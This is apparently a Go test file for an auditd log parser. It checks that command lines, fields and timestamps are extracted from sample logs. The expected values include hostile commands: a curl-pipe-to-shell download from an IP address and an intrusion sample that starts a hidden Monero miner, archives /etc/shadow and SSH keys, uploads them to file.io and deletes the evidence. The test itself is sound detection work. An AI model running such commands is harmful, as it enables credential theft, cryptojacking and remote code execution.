package auditd

import (
	"os"
	"strings"
	"testing"
)

func ler(t *testing.T, nome string) ([]Evento, int) {
	t.Helper()
	f, err := os.Open("testdata/" + nome)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	var evs []Evento
	_, ign, err := Ler(f, func(e Evento) error { evs = append(evs, e); return nil })
	if err != nil {
		t.Fatal(err)
	}
	return evs, ign
}

func TestExemplo(t *testing.T) {
	evs, ign := ler(t, "exemplo.log")
	if len(evs) != 7 || ign != 1 {
		t.Fatalf("%d eventos e %d linhas ignoradas; esperado 7 e 1", len(evs), ign)
	}
	e := evs[1]
	if e.Serial != 101 || e.Horario.Format("2006-01-02T15:04:05.000Z") != "2027-01-10T12:00:00.250Z" || strings.Join(e.Tipos(), ",") != "SYSCALL,EXECVE,CWD,PATH,PROCTITLE" {
		t.Errorf("evento 101: %v %v %v", e.Serial, e.Horario, e.Tipos())
	}
	if c := e.LinhaDeComando(); c != "bash -c curl http://203.0.113.9/x.sh | sh" {
		t.Errorf("linha de comando: %q", c)
	}
	if p := e.Campo("PROCTITLE", "proctitle"); p != "bash -c curl http://203.0.113.9/x.sh | sh" {
		t.Errorf("proctitle: %q", p)
	}
	for campo, v := range map[string]string{"exe": "/usr/bin/bash", "auid": "1000", "uid": "0", "pid": "2399", "ppid": "2345", "key": "pentefino-lab", "success": "yes", "tty": "pts0"} {
		if got := e.Campo("SYSCALL", campo); got != v {
			t.Errorf("SYSCALL %s = %q; esperado %q", campo, got, v)
		}
	}
	if e.Campo("CWD", "cwd") != "/home/ana" || e.Campo("PATH", "name") != "/usr/bin/bash" {
		t.Errorf("CWD/PATH: %q %q", e.Campo("CWD", "cwd"), e.Campo("PATH", "name"))
	}
	// campos de dentro do msg='...'
	l := evs[2]
	if l.Campo("USER_LOGIN", "acct") != "admin" || l.Campo("", "addr") != "198.51.100.9" || l.Campo("", "res") != "failed" || l.Campo("", "exe") != "/usr/sbin/sshd" || l.Campo("", "pid") != "3000" {
		t.Errorf("USER_LOGIN: %+v", l.Registros[0].Campos)
	}
	// argumento partido em pedaços, um deles em hexadecimal
	if c := evs[5].LinhaDeComando(); c != "ls -la /home/ana/x" {
		t.Errorf("argumento partido: %q", c)
	}
	// sem EXECVE, vale o proctitle
	if c := evs[6].LinhaDeComando(); c != "/tmp/negado" || evs[6].Campo("SYSCALL", "success") != "no" {
		t.Errorf("execução negada: %q", c)
	}
}

func TestAmostraDeTerceiros(t *testing.T) {
	evs, ign := ler(t, "gemini_intrusion.log")
	if len(evs) != 5 || ign != 0 {
		t.Fatalf("%d eventos, %d ignoradas", len(evs), ign)
	}
	var cmds []string
	for _, e := range evs {
		if c := e.LinhaDeComando(); c != "" {
			cmds = append(cmds, c)
		}
	}
	esperado := "sh -c ./.hidden_miner -o pool.monero.org:443|tar -czvf /tmp/.cache_bak.tar.gz /etc/shadow /home/webapp/.ssh/|curl -F file=@/tmp/.cache_bak.tar.gz https://file.io|rm /tmp/.cache_bak.tar.gz"
	if strings.Join(cmds, "|") != esperado {
		t.Errorf("comandos: %q", cmds)
	}
}

func FuzzLer(f *testing.F) {
	for _, n := range []string{"exemplo.log", "gemini_intrusion.log"} {
		b, _ := os.ReadFile("testdata/" + n)
		f.Add(string(b))
	}
	f.Add("type=X msg=audit(1.1:1): a0=' msg='b=\"")
	f.Fuzz(func(t *testing.T, s string) {
		_, _, _ = Ler(strings.NewReader(s), func(e Evento) error {
			_ = e.LinhaDeComando()
			_ = e.Tipos()
			return nil
		})
	})
}
